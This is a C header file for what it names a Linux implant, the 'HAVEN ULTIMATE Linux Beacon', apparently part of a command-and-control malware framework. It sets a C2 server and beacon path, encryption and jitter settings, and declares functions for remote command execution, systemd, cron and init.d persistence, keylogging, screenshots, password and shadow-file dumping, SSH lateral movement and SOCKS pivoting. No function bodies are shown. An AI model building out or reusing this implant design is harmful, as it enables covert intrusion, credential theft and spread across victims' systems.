/*
 * beacon.h — Linux Implant Header
 * HAVEN ULTIMATE Linux Beacon
 */

#ifndef BEACON_H
#define BEACON_H

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <pthread.h>
#include <time.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <sys/utsname.h>
#include <netinet/in.h>
#include <netdb.h>
#include <arpa/inet.h>
#include <fcntl.h>
#include <errno.h>
#include <dlfcn.h>
#include <curl/curl.h>
#include <openssl/ssl.h>
#include <openssl/evp.h>
#include <openssl/rand.h>
#include <jansson.h>

// ─── Configuration ────────────────────────────────────────────
#ifndef SERVER
#define SERVER "127.0.0.1"
#endif

#ifndef PORT
#define PORT 80
#endif

#ifndef PATH
#define PATH "/beacon/"
#endif

#ifndef ENCRYPTION_KEY
#define ENCRYPTION_KEY 0xAA
#endif

#ifndef SLEEP_DEFAULT
#define SLEEP_DEFAULT 60
#endif

#ifndef JITTER_DEFAULT
#define JITTER_DEFAULT 30
#endif

#ifndef MAX_TASKS
#define MAX_TASKS 10
#endif

#ifndef MAX_RESULT_SIZE
#define MAX_RESULT_SIZE 1048576  // 1MB
#endif

// ─── Status Codes ─────────────────────────────────────────────
#define STATUS_SUCCESS        0
#define STATUS_ERROR         -1
#define STATUS_NO_TASKS       1
#define STATUS_RETRY         2

// ─── Function Declarations ────────────────────────────────────

// Core beacon functions
int beacon_main(void);
void beacon_cleanup(void);
int beacon_heartbeat(void);
int beacon_checkin(void);

// Communication functions
int beacon_communicate(const char* data, char** response);
int beacon_send_result(int task_id, const char* result, const char* error);

// Task handling
int beacon_process_tasks(const char* tasks_json);
int beacon_execute_command(const char* cmd, char** result);

// Encryption
void xor_encrypt(unsigned char* data, int len, unsigned char key);
char* base64_encode(const unsigned char* input, int len);
unsigned char* base64_decode(const char* input, int* out_len);
char* encrypt_aes(const char* data, int* out_len);
char* decrypt_aes(const char* data, int data_len, int* out_len);

// System info
char* get_system_info(void);
char* get_network_info(void);
char* get_process_list(void);

// Persistence
int install_persistence(void);
int remove_persistence(void);
int systemd_persist(const char* name, const char* path);
int cron_persist(const char* schedule, const char* path);
int initd_persist(const char* name, const char* path);

// Post-exploitation
int screenshot(void);
int keylogger_start(void);
int keylogger_stop(void);
int dump_passwords(void);
int dump_shadow(void);

// Lateral movement
int ssh_exec(const char* target, const char* username, const char* command);
int ssh_key_persist(const char* username);

// Pivoting
int start_socks_proxy(int port);
int start_port_forward(int local_port, const char* remote_host, int remote_port);

// Utility
char* generate_id(void);
void sleep_with_jitter(int base_sleep, int jitter_percent);
int is_root(void);
char* get_temp_path(void);
int daemonize(void);

// ─── Global Variables ─────────────────────────────────────────
extern char g_implant_id[17];
extern int g_sleep_interval;
extern int g_jitter_percent;
extern int g_running;
extern char* g_temp_path;
extern pthread_t g_keylog_thread;
extern pthread_t g_socks_thread;

#endif /* BEACON_H */
